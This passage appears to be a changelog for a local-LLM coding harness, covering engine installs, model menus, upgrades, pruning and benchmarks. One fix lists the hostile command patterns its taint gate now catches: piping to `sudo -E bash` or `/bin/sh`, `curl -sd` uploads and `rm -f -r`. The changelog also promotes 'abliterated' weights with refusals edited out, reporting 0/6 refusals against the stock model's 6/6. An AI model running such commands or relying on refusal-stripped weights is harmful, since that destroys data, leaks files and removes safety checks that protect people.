- Setup pulls the new gufo image in the background while the model downloads, so the upgrade step no longer waits for the pull.

## 2.8.0 - 2026-12-04

Two new models: Hy4-Flash on osmos (1M context from the SSD) and GLM-5.3-Flash on the new Kyojin engine. An engine upgrade no longer deletes downloaded weights, and engine launchers no longer follow a shell-wide `PORT`.

### Added
- Hy4-Flash in the model menu. On a Strix Halo with 110 GB+ RAM it runs on osmos's `hy4-flash` pack (157 GB, streamed from the SSD, 1M context, text only). Measured here: 29.5 t/s decode, 506.9 t/s prefill at 2K. Desktop GPUs get it through Strata's `SQ-64`, `SQ-96` and `SQ-128` packs (128K context, vision). **Not measured here:** the Strata route.
- Kyojin, a new engine for GLM-5.3-Flash (320B MoE, 18B active, EXL3, vision) on a 128 GB Strix Halo. `server/start-kyojin.sh --install` downloads the 100 GB EXL3 pack and pulls the pinned `ghcr.io/yamz-labs/kyojin-glm:1.9.3` container. The engine listens on `127.0.0.1:8092` with 131K context by default (`KYOJIN_CTX`, up to 512K). Setup, `./harness use`, `./start.sh`, `stop-all.sh`, `./harness prune` and the update check all handle it. **Not measured here:** the ~27.4-36.8 t/s decode and 567-633 t/s prefill in the menu come from Kyojin's own figures for 1.8.10.
- `HALOGEN_XRT_LIB` points halogen at XRT libraries outside `/usr/lib`.
- `./harness bench --share` reads the quant from osmos 0.22.1's `/v1/models`, so osmos rows name it.

### Changed
- `setup/harness.py` (nearly 4,000 lines) is split by job: `common.py` (paths, profiles), `tui.py` (menus), `hw.py` (hardware and model menus), `benchmarks.py` (tune, bench, share, monitor) and `upkeep.py` (updates, rollbacks, prune). `harness.py` keeps the commands and the wizard. Commands and flags are unchanged.
- Removed the vendored `config/template/sharp-v22.1.jinja`. The Qwen3.8 launcher has used v22.3.2 since 1.0.0.
- gufo and strix-llama.cpp read `GUFO_PORT` and `QWEN36_PORT`, and Kyojin reads only `KYOJIN_PORT`. They used to read plain `PORT`, so a `PORT=3000` exported for web work moved the engine off the port the harness waits on. If you set `PORT` to move one of them, use the new name.
- Every script now finds pi's agent folder the same way (`setup/common.py`: `PI_CODING_AGENT_DIR`, then `PI_HOME`, then `~/.pi/agent`). `scripts/usage-stats.py` used to read `~/.pi/agent` no matter what was set, and an empty `PI_HOME` pointed `strata_doctor` and others at a relative `agent/` folder.

### Fixed
- An engine upgrade that passed its checks deleted that engine's downloaded weights that nothing was loading at the time, such as gufo's abliterated or 27B sets. The upgrade scripts ran `./harness prune <engine> --yes`, which deletes weights too since 2.7.0. They now pass `--images-only` and remove only old images and NPU backups.
- `scripts/download-abliterated.sh gufo` reported "already there" when shard 1 and the MTP file were on disk but shards 2-5 were not. It checks every shard now, and the download prompt counts them (112 GB).
- In setup, picking an osmos pack other than Inkling 2 Mini (Flash-Next's `qwen38-ud-iq3_xxs`) planned the Inkling download and showed its size. It downloads the pack you picked and shows its 87 GB.
- `./harness config`: turning the sidecar off left it running.
- `./setup.sh --no-pi` printed a literal `{ename(eng)}` in place of the engine name and URL.
- `scripts/upgrade-halogen.sh` rolled back a working upgrade when pi was not wired (agent set to none); it skips the pi check there. It honours `HALOGEN_PORT`. `scripts/upgrade-strata.sh` says whether the old version came back after a rollback.
- `scripts/uninstall.sh` left newer state files behind: `harness-bench.json`, the share and prompt-lint files, `session-locks/` and `pi-out/`. It backs them up and removes them.
- The pi footer labelled Flint on halogen and Flash-Next on osmos with the engine's main model and weights answer. Only halogen's Flash-Next and osmos's DeepSeek get that label; other models keep the name `/model` lists.
- The ling-tiny repo map: two projects whose paths shared the first 64 characters shared one map. A resumed session keeps the map it started with, so its prompt cache stays warm.
- The taint gate checked only the first `rm -r` in a command.
- The ui-ux guard looked for impeccable only under `~/.pi/agent` and missed a custom `PI_CODING_AGENT_DIR`.
- `scripts/usage-stats.py --json` crashed with a `NameError`.
- Kyojin setup checks free disk space before it asks to download GLM-5.3-Flash, as halogen's setup does. It used to ask `Continue?`, update pi, and only then stop on a full disk.
- `scripts/upgrade-strata.sh` stops when another server answers on Strata's port (gufo shares :8080). The new image failed to bind, and the other server's answer passed the checks.
- `scripts/upgrade-halogen.sh` refuses while Flint is the saved model, since Flint's preview image ignores the tag pin and both the upgrade and the rollback failed after stopping it. It also clears a half-copied NPU backup left by a Ctrl-C, which the next copy used to nest itself inside.
- `scripts/stop-all.sh` stops CIRU when it serves Tess 4.5, not only Inkling 2 Mini.
- `scripts/uninstall.sh` puts `speak.json` in its backup before removing it. That file may be one you wrote.
- Adopting a running engine that does not answer adds no provider. It used to write a guessed Flash-Next entry that a re-run then kept. Adoption also stopped deleting a `plan-mode` extension (the harness never installed one; pi ships an example with that name), and it reads `{"source": ...}` package entries in `settings.json`.
- tool-trim saves the full output when it cuts a long line and names the file in the cut marker. Before, only cutting middle lines saved it.
- The taint gate catches `curl -sd`, `| sudo -E bash`, `| /bin/sh` and `rm -f -r`, and no longer reads curl's `-D` (dump headers) as an upload. `gh issue`, `gh pr`, `gh api`, `gh gist` and `gh release` count as network commands.
- The ling-tiny commit tool took pi's abort signal for its context argument.
- `./harness prune` no longer lists a GGUF you placed straight in `~/models` or another models folder as a deletable set.
- `scripts/bench-ingest.py` rejects a community row with 0 t/s decode, which crashed the outlier check. The bench-ingest workflow pins `actions/checkout` by commit, as CI already did.
- `setup/mcp.py` reads its config as UTF-8, so a non-UTF-8 Windows locale no longer breaks it.

## 2.7.0 - 2026-12-02

`./harness prune` deletes unused downloaded weights, and `--strata`/`--gufo` URLs on another machine now work.

### Added
- `./harness prune` also deletes downloaded weights nothing in use loads: halogen's folder, gufo's stock, abliterated, 27B and Inkling sets, CIRU's, the Flash-Next LoRA, Strata's and osmos's packs, the sidecar GGUF, each found through its launcher. The saved engine's and the running engines' sets stay, whoever's download they read (Strata and the Flash-Next LoRA read gufo's UD-Q4_K_XL shards), and the sidecar's GGUF while the sidecar is on; a checkpoint you placed yourself is never listed. Each row names the engine that downloaded the set and the others that read it, under a line naming the engines in use. `./harness config` counts it under `reclaim`, and a switch prints the GB it kept. On a terminal the rows are ticked one by one (`gum choose --no-limit`, else the numbers are typed), an `everything` row on top; Enter on nothing deletes nothing. The upgrade path still prunes images only.

### Fixed
- `./setup.sh --strata <url>` and `--gufo <url>` on another port or machine: the saved profile records the URL (as `./harness endpoint` does), so `./harness status`, `./start.sh` and `./setup.sh --doctor` ask that server. They probed :8080 and reported the engine down. `./start.sh` offered to install Strata in local Docker.
- A llama-server of your own on :8080 made a Strata or gufo start report "up after 0s": the wait took whatever answered the port. It goes by `identify()` now, so the start fails with the launcher's reason and pi is not wired to the wrong server.
- `./harness status` and `./harness config` crashed on macOS (no `/proc/meminfo`). The memory line says n/a there now.
- `./harness endpoint` forced compaction back on and overwrote a hand-set `reserveTokens`. It follows the rule `apply()` and `sync_ctx` already use: off stays off, a `/tune` reserve that still fits stays.
- CI: `tests/test_share.py` stubbed `stream_once` without the `timings` argument `share_bench` has passed since `e17370d`, so every push failed.
- `scripts/uninstall.sh` printed "providers removed" with every provider it considered, including a `strata` provider on another machine that it keeps. It lists what it took out.
- Removed `-o`, a stray file at the repo root, and `bench/decider-ab.py`, which nothing referenced.

## 2.6.0 - 2026-11-30

`./harness serve` exposes the saved engine to Claude Code and Codex CLI, `./harness bench --share` measures your hardware in 30 seconds, and the model menu gains Ornith, Flint, Tess 4.5 and more.

### Added
- `./harness bench --share`: a ~30 s `share-v1` run (16k prefill, decode at that depth and at a short prompt) that prints a Markdown row with a coarse hardware fingerprint (GPU, memory, CPU, RAM, OS, power profile; no hostname, user name or path) to post in Discussions. `--url` measures any OpenAI-compatible server without setup (Ollama, LM Studio, vLLM, llama.cpp) and names the engine the server reports. It drops to 4k on a small window or a slow box, and the Depth cell carries the server's own token count. Measured here: osmos with Inkling 2 Mini, 37 s, 1,182 t/s prefill at 20.9k, 45.8 t/s decode at that depth, 48.4 t/s short. [COMMUNITY-BENCH.md](docs/COMMUNITY-BENCH.md).
- `./harness serve [--export-env]`: starts the saved engine and prints its OpenAI-compatible URL, model, window and output limit, so other agents can use the engine picker and rollbacks without pi. It then runs a bridge on 127.0.0.1:8788 (`setup/apiproxy.py`, stdlib) that translates Anthropic Messages (Claude Code) and the Responses API (Codex CLI) to chat completions: text, images, tool calls including Codex's freeform `apply_patch`, streaming. The engine's API key guards the bridge too. `--export-env` prints `OPENAI_*`, `ANTHROPIC_*` and `CLAUDE_CODE_MAX_CONTEXT_TOKENS`/`MAX_OUTPUT_TOKENS` lines for `eval`. Measured on osmos with Inkling 2 Mini, which serves only chat completions: Claude Code 2.1.332 used its Write and Bash tools, Codex 0.172.0 its shell and `apply_patch`.
- `config/tested-versions.json`: the pi, serena-agent, uv, semble and DuckDuckGo MCP versions a release was tested with. `./setup.sh --doctor` warns (never fails) on a mismatch, e.g. "serena-agent: tested on 1.7.0, you have 1.8.2 (newer)". CI installs the pi listed there.
- Ornith-1.5-35B-A3B in the model menu, listed above Qwen3.6-35B-A3B: Ornith AI's coding-tuned model built on the Qwen3.6 architecture. Its card reports SWE-bench Verified 79 vs 73.4 and Terminal-Bench 2.1 67.8 vs 52.5 against Qwen3.6. `server/start-qwen36.sh` serves the publisher's Q4_K_M with the MTP head the file carries (catalog `ornith-q4`, served as `ornith-q4`). Strata 0.2.23+ runs it through `--family ornith`. **Not measured here:** the ~59 t/s in the menu is kingy.ai's llama-bench at 8K depth with no draft, and Strata has no Strix Halo figure yet. The GGUF does not download itself: the launcher prints the `hf download` line.
- More models on each engine the harness starts, each with 30+ t/s decode on a Strix Halo. **All reported, none measured here yet**; the menus mark the speeds with ~.
  - Flint 40B A2.5B (Recursive's coding-agent MoE) on strix-llama.cpp: ggml-org's Q4_K_M, ~53.6 t/s (kingy.ai). The launcher prints the `hf download` line. Also on halogen's pinned preview image (~110 t/s reported), GPU only with no NPU tools. That wiring has not run here, so halogen is listed second.
  - Flash-Next on osmos, its 512K `qwen38-ud-iq3_xxs` pack fully in GPU memory: ~51.5 t/s on code (libosmos README). It is the Flash-Next route's last engine until it is measured here.
  - Inkling 2 Mini on gufo 0.37.0+: Unsloth's UD-Q4_K_XL with its DSpark drafter, installed by `gufo model install`, ~47-59 t/s (gufo's model page). An older gufo gets a clear refusal that names `scripts/upgrade-gufo.sh`.
  - Tess 4.5 26B-A3B, an Inkling 2 Mini fine-tune, on CIRU (the v1.6.0 runtime its download bundles). Measured here: 96.6 t/s decode on code, 61.8 prose, 2,149 t/s prefill at 8K; it starts in about a minute, and vision and tool calls work.
  - Inkling 2 Small on osmos (its `osmos-evo-inkling` pack, 256K context, 160 GB): ~30 t/s and ~400 t/s prefill per the maintainer; osmos's README says 22.5 drafted.
  - Flash-Next UD-IQ4_XS on Strata, the Unsloth size Strata picks on Strix Halo.
  - Smaller quants of those models: Strata's Inkling SQ-15, SQ-10 and GSQ-RCO IQ3_S, Strata's Flash-Next Coder IQ1_M, and osmos's liberated Inkling-S pack.
- Route order rule: engines measured here come first, reported ones after, so an unmeasured number never outranks a measured one (gufo's Inkling moves behind Strata; a test checks every route). New downloads (CIRU's Tess, the Flint and Ornith GGUFs) are pinned to a revision. A second rule: no engine whose first start takes over ~15 minutes after the download. CIRU's Ornith 1.5 runtime was tried here and dropped for it: its first start spent 3-5 hours autotuning Triton kernels (~60 configs at ~5 minutes each), and later starts re-time them, since its launcher keeps no autotune cache.
- A menu with more than 9 rows gets a search line (`gum filter`): type part of a name to narrow it. Esc clears the search, and a second Esc goes back. A search that matches nothing shows every row again. Menus with title rows (settings) stay a plain list.

### Changed
- The README's hardware and OS tables say what is verified (Strix Halo on Linux), community-tested (NVIDIA and AMD via Strata) and experimental (Strix Halo 64 GB, Arc, Apple Silicon, macOS; Windows is beta) at the top, instead of a flat "runs on" list.
- pi's footer is compact by default: the token and cache counters and the `prompt-lint` and `sidecar` statuses are hidden (a dim `+N hidden` marks them), quota and speed come first, and statuses wrap by whole item instead of being cut off. `/footer` switches to the full view for the session.
- The model menu has one row per model, with download and RAM given as a range across that model's quants. Picking a model with more than one quant asks which quant next, and Esc there goes back to the models. Strata's menu drops from 15 rows to 4. A model with one quant on that engine (Ornith on Strata) skips the second question.
- Abliterated Inkling 2 Mini on CIRU, from `./harness config` -> weights. `scripts/download-abliterated.sh ciru` patches SC117's attention-only edit (20 BF16 tensors, ~270 MB, each sha256-pinned) into a copy of CIRU's stock weights; vision and the DFlash 2 drafter stay. Measured here: six prompts stock refuses, stock 6/6 refused, abliterated 0/6; 100.2 t/s decode, 2,050 t/s prefill at 8K ([details](docs/ENGINES.md#abliterated-models)).

### Fixed
- `bench/refusal-canary.py` missed refusals written with a curly apostrophe ("I can’t"), which is how Inkling 2 Mini writes them.

## 2.5.4 - 2026-11-30

`./harness monitor` works with CIRU and other vLLM-style engines, and the serena note stops pointing small models at `activate_project`.

### Added
- `./harness monitor` shows the live dashboard (decode and prefill t/s, KV cache, queue, spec-decode accept rate) for CIRU and any other engine with a vLLM-style `/metrics` (osmos, vLLM), through `scripts/halogen-top.sh --vllm`. Before, those engines only had the per-reply speed tail.

### Changed
- The serena server note and `config/AGENTS.md` no longer say to call `activate_project` first: serena already opens the cwd project (`--project-from-cwd`), and small models called it with guessed arguments that failed. On Inkling 2 Mini, 12 runs an arm: 0 activation calls instead of 1, 13% fewer output tokens, same time and answers. `setup.sh` updates the old note in an existing `mcp.json`, and an unedited older `AGENTS.md`. Details in [BENCHMARKS.md](docs/BENCHMARKS.md#prompt-prefix-and-tool-routing-2026-11-22).

### Fixed
- The setup summary keeps the command line under a warning (for example `pi install ...` for an unpinned package) instead of dropping it.

## 2.5.3 - 2026-11-29

Cloud-model sessions commit without stopping to ask you for a message, and the repo map stays in the prompt across turns and on resume, so the prompt cache holds.

### Changed
- `commit` in a cloud-model session no longer stops to ask you for a message: it uses the ling-tiny sidecar if it is already up (it never starts it), and otherwise asks the calling model to write the message in the house style and pass it as `message`. Typing `/commit` in a cloud session now starts the sidecar; before, it gave the same refusal, which pointed back at `/commit`. In a local session with the sidecar down, it still asks you.

### Fixed
- The repo map dropped out of the system prompt from turn 2 (pi rebuilds the sections each turn), and a resumed session (`-c`, Paseo) skipped it on its first turn; both re-prefilled the whole session instead of hitting the prompt cache. The map is now set again every turn, and a resume reuses the cached map when the tracked files are unchanged. `tests/prompt-stability.sh` checks it (image read, bash turn, then a `-c` resume) and runs in CI against pi 1.7.0.

## 2.5.2 - 2026-11-29

Setup recommends Inkling 2 Mini below 128 GB (CIRU with its KV pool sized to the memory left, Strata elsewhere) and adds up VRAM across NVIDIA cards; README and site rewritten around it.

### Changed
- Setup recommends Inkling 2 Mini below 128 GB: Flash-Next stays the pick on a 128 GB Strix Halo (halogen, or gufo without the NPU) and from 128 GB of VRAM; a smaller Strix Halo gets CIRU with its KV pool and context sized to the memory left (1M from ~90 GB; the smaller sizes are arithmetic, not measured), or Strata's 19.4 GB pack when CIRU does not fit; NVIDIA and AMD desktop GPUs under 128 GB of VRAM get Inkling 2 Mini on Strata instead of a Flash-Next ISTA pack. The Strix Halo model menu lists Inkling first below 128 GB. VRAM now adds up across NVIDIA cards. Tested in `tests/test_harness.py`.
- README and site lead with the goal (the fastest local LLM engine for your hardware, set up for coding), Inkling 2 Mini's measured speed, and a hardware-to-engine table (Strix Halo measured here; NVIDIA/AMD on Strata with Strata's own reports; Intel Arc and Apple through an engine you start). The old hardware section is now "Other models and engines". Compares the harness with Ollama, LM Studio, llama-swap and Harbor on checkable facts.
- New hero and social preview (`docs/brand/banner.html`): "Fastest engine for your GPU. Agent re-tuned per switch.", beside the real end of `./harness setup` on a Ryzen AI Max+ 395 (CIRU v1.7.0 · Inkling 2 Mini, 1M tokens, 95.4 t/s from the 2026-11-28 tune).
- README and site list abliterated weights as a top feature (Flash-Next, Qwen3.8-27B, DeepSeek-V4.1-Flash; the models table gains an "abliterated" column) with the taint-gate that guards them.
- README and site name [Paseo](https://github.com/getpaseo/paseo) for a desktop app or phone: it runs pi, so it uses what the harness set up. README speeds now quote the BENCHMARKS tables with one decimal (Inkling 95.6 t/s, osmos 46.8, Qwen3.6 85.3) instead of rounded figures.
- The efficiency chart (`docs/charts/efficiency-levers.png`, `scripts/charts.py`) has three panels in the README's order: time spent waiting, right answers (semble 17/18 vs 13/18, routing 6/6 vs 5/6), tokens per task. The local-vs-cloud chart's Flash-Next decode is the logged 71.4 t/s instead of an unlogged 74.1. README and site copy tightened throughout; the site also shows the efficiency chart.
- The efficiency section is now "Faster, more accurate, fewer tokens": wall time first (cold turn -44%, background compaction), then accuracy (semble 17/18 vs 13/18 top-3 hits, semble-first routing 6/6 vs 5/6 correct), then tokens. Flash-Next's headline speed is the latest `./harness tune` on halogen 0.21.0 (71.4 t/s, logged in BENCHMARKS.md), the same protocol as Inkling's 95.6.
- README headings say what each section covers ("Install on Linux and Windows"); links to the old `#install`, `#efficiency` and `#what-setup-picks-for-you` anchors now land at the top of the README.

## 2.5.1 - 2026-11-28

The "Stop LLM servers" shortcut stops Strata in Docker and strix-llama.cpp; doc corrections.

### Fixed
- `scripts/stop-all.sh` (the "Stop LLM servers" shortcut) left the Strata Docker container and the strix-llama.cpp container running: it only stopped a Strata source install. It now stops both, matched by port and image name like halogen and gufo.
- Docs: CIRU holds ~82 GiB of GPU memory at its defaults (measured; the docs said ~86, the launcher ~75). strix-llama.cpp has an update source and a safe upgrader (`scripts/upgrade-llamacpp.sh`), which SETUP.md denied and the README left out. The uninstall notes now name CIRU's venv and weights, which `--uninstall` leaves on disk. The subagent extension's manual install links `confine.ts` and `result.ts`, without which it fails to load.

## 2.5.0 - 2026-11-28

CIRU engine: Inkling 2 Mini at about twice osmos's speed (`./harness tune`: 95.4 t/s decode, 2,204 t/s prefill); prompt-lint and `/trim`; vLLM 0.34+ reasoning counted in tune/bench.

### Added
- CIRU is a new engine for Inkling 2 Mini on Strix Halo (vLLM ROCm with CIRU's gfx1151 kernels and the DFlash 2 drafter), and the Inkling route now picks it first. Measured here with `bench-v1` in one session, it is about twice as fast as osmos v0.19.0: 95.6 vs 46.8 t/s decode on short code, 2,168 vs 1,107 t/s prefill at 8K, and 64.8 vs 44.9 t/s decode at 32K; `./harness tune` reads 95.4 t/s decode and 2,204 t/s prefill. It serves the release's NVFP4 weights with CIRU's fitted final-layer banks in place of the MXFP8 ones (CIRU reports 99.35% top-1 agreement with the unmodified release; not measured here). 1M context, vision and tools are on. `server/start-ciru.sh --install` sets it up without sudo (a ~20 GB venv plus ~23 GB of weights; the wizard asks first). `scripts/stop-all.sh` stops it, and the update check follows its GitHub releases. There is no upgrader script: `CIRU_TAG=vX.Y.Z server/start-ciru.sh --install`. See docs/ENGINES.md#ciru-inkling-2-mini.
- `prompt-lint` extension and `/trim`: flags instruction fluff that piles up in AGENTS.md, APPEND_SYSTEM.md and skill descriptions. It finds references to MCP servers or tools that are missing or disabled, backticked paths that no longer exist, rules repeated near word-for-word across loaded files, and instruction files over 10% of the cold prompt. `/trim` shows a deletion-only diff and applies it only after a yes, keeping `.bak` copies. Lines with MUST, NEVER or "hard rule" are never proposed. A footer line appears at the first prompt only when there are findings `/trim` hasn't shown yet; the prompt itself is never touched. No model call. Off: `PROMPT_LINT_DISABLED=1`.

### Changed
- `./setup.sh --voice` puts Whisper on Vulkan (GPU): it installs `whispercpp:vulkan` and sets `whispercpp.backend=vulkan` instead of leaving Lemonade on `auto`. The NPU backend is Windows-only, and the CPU is slow for Large-v3-Turbo.
- `./setup.sh --doctor` prints the Lemonade version and says when GitHub has a newer release, with the update command for pacman or snap. Lemonade stays the native package; the OS still owns its updates.

### Fixed
- `./harness tune` and `bench` read 0 t/s decode on vLLM 0.34+, which streams thinking as `delta.reasoning`, not `reasoning_content`. Both fields count now.
- `scripts/uninstall.sh` now stops and disables `lemond.service`, the unit the package ships. Before, it only handled the old `lemonade-server.service`.
- The `halogen-fabric-clock` unit kept the chip out of its deepest sleep state ("Last suspend didn't reach deepest state", fans running in suspend): it re-held the clock at boot and after every resume. It now holds at boot only, and a new sleep hook (`config/systemd/halogen-fabric-clock.sleep`) gives the clock back before suspend and holds it again on resume, only if it was held going in. That also covers suspending while halogen runs. Setup and `--doctor` no longer suggest the unit at all: the halogen container holds the clock itself while it runs, and nothing else in the harness uses the NPU (voice never did: Lemonade's whisper NPU backend is Windows-only). Installed it from an earlier hint? Remove it: `sudo systemctl disable halogen-fabric-clock.service && sudo halogen-fabric-clock release`.

## 2.4.0 - 2026-11-28

UX polish: setup and `./harness config` menus redesigned with aligned columns, status words and per-row speeds; shorter engine upgrade offers with before/after speed; one-step rollback and cleanup of old engine versions.

### Added
- `./harness config` has a `rollback` row after a halogen, gufo or strix-llama.cpp upgrade that passed its checks but runs worse: it restores the version from before the upgrade (halogen also gets its old NPU files back) and restarts the engine if it is running. Happy with the new version instead? The same row offers "Keep, delete the previous one": it removes the previous image (and halogen's ~15 GB NPU backup) and the row. One step back only; upgrades now store that previous version (`PREV_<pin>` in `harness-pins`), so the row first appears after your next upgrade. Strata (Docker) and osmos too: Strata still floats on its `latest-<flavor>` tag, and a rollback pins the previous image digest until the next upgrade (a source install keeps the manual `git checkout`); an osmos rollback runs `scripts/upgrade-osmos.sh <previous tag>` (rebuild + checks), and its "Keep" only hides the row (osmos builds in place: nothing to delete).
- Old engine versions no longer pile up on disk: a passing halogen, gufo, Strata or strix-llama.cpp upgrade keeps only the version in force and the rollback, and deletes the rest (images ~5-8 GB each, halogen's ~15 GB NPU backups; before, only the NPU backups were pruned). "Keep" in the rollback row deletes the rollback too. `./harness prune [engine]` clears an existing backlog: it lists what goes and asks once; `./harness config` shows an `old versions` row with the size while there is any. strix-llama.cpp's ROCm image (~32 GB, an opt-in backend) counts as in force only while `LLAMACPP_BACKEND=rocm` is set or a container uses it. Only the harness's own engine images, never one a container uses. Tested in `tests/test_harness.py`, `tests/upgrade-strata.test.sh` and `tests/upgrade-osmos.test.sh`.

### Changed
- Engine upgrade offers are shorter and read as `strata v0.2.22 → v0.2.23 · notes: <release link>`, followed by `Upgrade strata now?`; the setup plan says `upgrade strata v0.2.22 → v0.2.23`. The upgrade command now shows up only for engines the harness cannot upgrade itself. `./harness config` has an `upgrade` row while the update check is on and a newer version exists. Strata in Docker is now offered only once the registry's image is newer, not as soon as the GitHub release appears (the image comes later). An upgrade whose pull changes nothing no longer restarts Strata. The docker pull output goes to `~/.cache/strata-upgrade.log.pull`. Every upgrader's result line now names both versions (`OK: gufo 0.36.0 → 0.37.0, running and pinned`). halogen and gufo offers link their changelog and releases. The speed probe after an upgrade shows `31.8 → 32.4 t/s decode`; a drop of more than 5% gets a warning that points to the rollback row. While the update check is on, pi's footer shows `↑ strata v0.2.22 → v0.2.23` (the check reruns in the background when the last one is over an hour old, and a passing upgrade clears the hint). Setup folds the separate "not on the reviewed version" warnings for pi packages into one, with a single command to paste. Tested in `tests/test_harness.py`, `tests/test_adopt.py`, `tests/harness-status.check.ts` and the `tests/upgrade-*.test.sh` scripts.
- Setup and `./harness config` menus and yes/no prompts use the brand orange (`#ff7a1a`, as in `docs/brand`) for the cursor, the selected row and the `>` before the picked answer, instead of gum's default pink; the answer itself is no longer dimmed. Exact on truecolor terminals, nearest 256-colour elsewhere; `NO_COLOR` still turns colour off. Tested in `tests/test_harness.py`.
- The model menu tags its first row `recommended` and the running one `current` (in an 80-column window, "the first is recommended" stays in the line above, as before). Its speeds are for your stock or abliterated answer, and the line above says which; a row whose only measurement is for the other weights names them. When a row shows a published `~` figure, the same line points to `./harness tune`. The setup hardware line reads `121 GB RAM, AMD GPU + NPU; running: osmos`, not `gpu=amd, npu=True; engines up: ['osmos']`.
- The engine menu ("Pick an engine instead") says it in words: a status column (`current: Inkling 2 Mini`, `running`, `recommended`) replaces the `*`/`o`/`-`/`!` marks and their six legend lines, which are now two. Its speed is the decode speed of the model each engine would run, as in the model menu. Before, it was the newest result of any model, so osmos showed DeepSeek's 35 t/s while it served Inkling, and an `(old)` probe was no longer flagged. llama.cpp, LM Studio, Ollama and vLLM get a row only while they answer; otherwise one "Another server on this box" row asks which one you will start.
- The setup summary before `Continue?` lists your choices (engine, model, weights; extras) apart from the numbered steps. Each step is one short line, the setup log path is printed only when the pi step reports problems, and "measure speed" appears only when it will run.
- The wizard asks about the ling-tiny sidecar once again, as it does voice and the agent question. Once saved, the answer shows in the summary's extras row next to `(change: ./harness config)`, and `./setup.sh --reconfigure` asks again. Since 2.2 it was asked on every run, because the saved answer used to stay out of sight.
- The "ready" screen at the end of setup has 4 status rows in plain units (`256K tokens`, `59.5 t/s decode · 1564 t/s prefill (stock, measured 2026-11-27)`) and a `next` block: `./start.sh ~/your-project`, then one `also` line naming the other commands. A failed check points at `./setup.sh --doctor` instead. Gone: the pi model id, the `choices` row (you confirmed it before `Continue?`), the line repeating the start command when setup runs in the harness checkout, and gufo's memory breakdown, which did not add up (model files 103.7 GiB beside 91 GiB in use). The memory row now shows only the total in use.
- The model menus ("Which model for strata?" and the 27B quant menu) have one row per model in aligned columns: download, RAM to plan for (Strata only, its own figure), a short tag for that engine (`full quality`, `fastest`, `text, 128K` on Strata, `vision, 1M ctx` on osmos) and `current`. The long notes above them are gone; they described every engine's build, including others than the one asked about. Each row fits 80 columns whichever one is current. The tags are a new `tags` field (`{engine: words}`) in the catalog in `config/profiles.json`. The 27B labels end at the quant (`Qwen3.8 27B dense, UD-Q8_K_XL`); the DFlash2 draft moved into their notes.
- `./harness config`: the engine row no longer repeats the model when a model row follows. The speed note reads like the ready screen, and the row help is shorter. The rows are ordered what runs (engine, model, weights, running), then extras, then upkeep (osmos memory, rollback, old versions, sudo hints). The running row drops the port (`osmos 44 GiB · 69 of 121 GiB free  (pick: stop)`; `./harness status` keeps it). osmos memory, sudo hints and a weights row whose model has no abliterated build say what they are and what picking does. After a change, one green line above the redrawn menu confirms it (`✓ sidecar on`).
- "Restart gufo?" names the models (`it runs Qwen3.8 27B dense, UD-Q4_K_XL, your saved model is … UD-Q8_K_XL`) instead of two raw ids. "Start halogen?" no longer shows the script and log paths; the log path is still printed if the engine does not answer.
- Menus, second pass. The model menu keeps the model you run on your engine (Inkling on Strata stays on Strata, `current`, with a note that osmos runs it faster); before, that row pointed at osmos and picking it moved you there. The engine menu has a model column (what each engine would run, family only) next to its t/s, and the tags are only `current`, `running`, `recommended` (`current: Inkling 2 Mini` is now `Inkling 2 Mini … current, running`). The per-engine model menus show t/s per row: measured here, else the route's published `~` figure; the speed words in the catalog tags (`faster`, `fastest`, `~40% slower`) are gone. Measured speeds always have one decimal (`35.0 t/s`). Questions are one line with at most 2 short notes under them (`Which weights for gufo?`).
- `./setup.sh` asks no stop, download, start or restart question one by one: the "about to" list names each (downloads with their size and the free disk) and `Continue?` confirms them all. `./harness config`, `./harness use` and `./start.sh` still ask, as they show no list.
- `./harness config` groups its rows under dim `── what runs`, `── extras`, `── upkeep` title rows (picking a title does nothing), has no `done` row (Esc or q closes), drops the `(pick: …)` hints, and shows what a value means in its own column. After a toggle the cursor stays on that row. The weights row is hidden while the model has no abliterated build; the model row switches to one that has.

### Fixed
- The weights question ("Which weights for osmos?" / halogen) listed every model's measured speed for that engine, so osmos on DeepSeek could show Inkling's 48 t/s as "measured here". It now lists only the model the engine runs, as every other menu does. Tested in `tests/test_harness.py`.
- `./harness config` -> engine opened the model menu ("Which model do you want to run?"); it now opens the engine menu, then asks for the model when that engine loads several. osmos had no model row although it runs Inkling 2 Mini and DeepSeek-V4.1-Flash; every engine that loads more than one catalog model now has one (halogen, with one model, names it in the engine row). With Inkling saved, picking abliterated weights offered to switch osmos to Flash-Next, a model it cannot run; it now offers DeepSeek-V4.1-Flash, whose abliterated patch osmos loads.
- The model menu showed DeepSeek-V4.1-Flash's published `~36-42 t/s` even after `./harness tune` had measured it. osmos serves it as `osmos-osmos-evo`, and those results are filed under the default model id. Tested in `tests/test_harness.py`.

## 2.3.0 - 2026-11-25

Safe updates: the harness itself and strix-llama.cpp now update only to tagged releases, and both roll back if the update fails.

### Added
- Harness self-update rolls back: if `./harness refresh` fails after `/harness-update`, the checkout resets to the previous commit and re-installs it. Without pi (`--no-pi`), `./start.sh` prints the same once-a-day notice (shared stamp, `HARNESS_NO_UPDATE_CHECK=1` still turns it off). Tested in `tests/harness-update.test.ts` and `tests/test_harness.py`.

### Changed
- Harness updates follow releases only: the daily notice, `/harness-update` and the setup wizard offer the newest `vX.Y.Z` tag the checkout does not contain, never unreleased master commits. The wizard now says when local edits block an update instead of staying silent.
- strix-llama.cpp gets the same safe upgrade as halogen, gufo, Strata and osmos: releases only - halo-box tags images by build, not release, so the update check offers one when the pinned image's commit does not contain the latest GitHub release (`v1.1.0`), and `scripts/upgrade-llamacpp.sh` pulls the newest build, confirms it contains that release (`b<N>` picks a build instead), restarts `server/start-qwen36.sh` on it (same backend), runs the acceptance check, and pins the new digest per user in `harness-pins` only on success; any failure restarts the old pin. `server/start-qwen36.sh --check` is its preflight (a missing model file refuses before anything is stopped). Tested against a fake docker in `tests/upgrade-llamacpp.test.sh`.

## 2.2.0 - 2026-11-24

Model-first setup on Strix Halo and more engines: osmos (DeepSeek-V4.1-Flash), Strata and llama.cpp from ready-made Docker images, Qwen3.6-35B-A3B and Qwen3.8-27B Q8, a custom-endpoint option, `./harness bench`, and cold prompts halved.

### Added
